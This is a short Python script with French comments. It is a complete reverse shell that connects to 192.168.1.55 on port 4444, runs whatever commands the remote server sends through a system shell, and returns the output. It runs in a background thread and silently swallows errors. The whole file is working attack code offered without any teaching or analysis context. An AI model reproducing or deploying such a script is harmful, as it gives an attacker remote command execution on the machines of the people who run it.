import socket
import subprocess
import threading
import time

server_address = '192.168.1.55'  # Adresse du serveur
server_port = 4444                # Port du serveur

running = True
conn = None

def socket_loop():
    global conn, running
    try:
        conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        conn.connect((server_address, server_port))

        while running:
            # Envoyer un prompt au serveur
            conn.send(b'$ ')
            command = conn.recv(4096).decode('utf-8').strip()

            if not command or command.lower() == 'exit':
                running = False
                break

            # Exécuter la commande localement
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True
            )

            output = result.stdout + result.stderr
            conn.send(output.encode('utf-8'))

    except Exception:
        # Ignorer les erreurs silencieusement
        running = False
    finally:
        if conn:
            conn.close()

# Lancer la boucle réseau en arrière-plan
threading.Thread(target=socket_loop, daemon=True).start()

# Maintenir le script actif tant que running = True
try:
    while running:
        time.sleep(1)
except KeyboardInterrupt:
    running = False
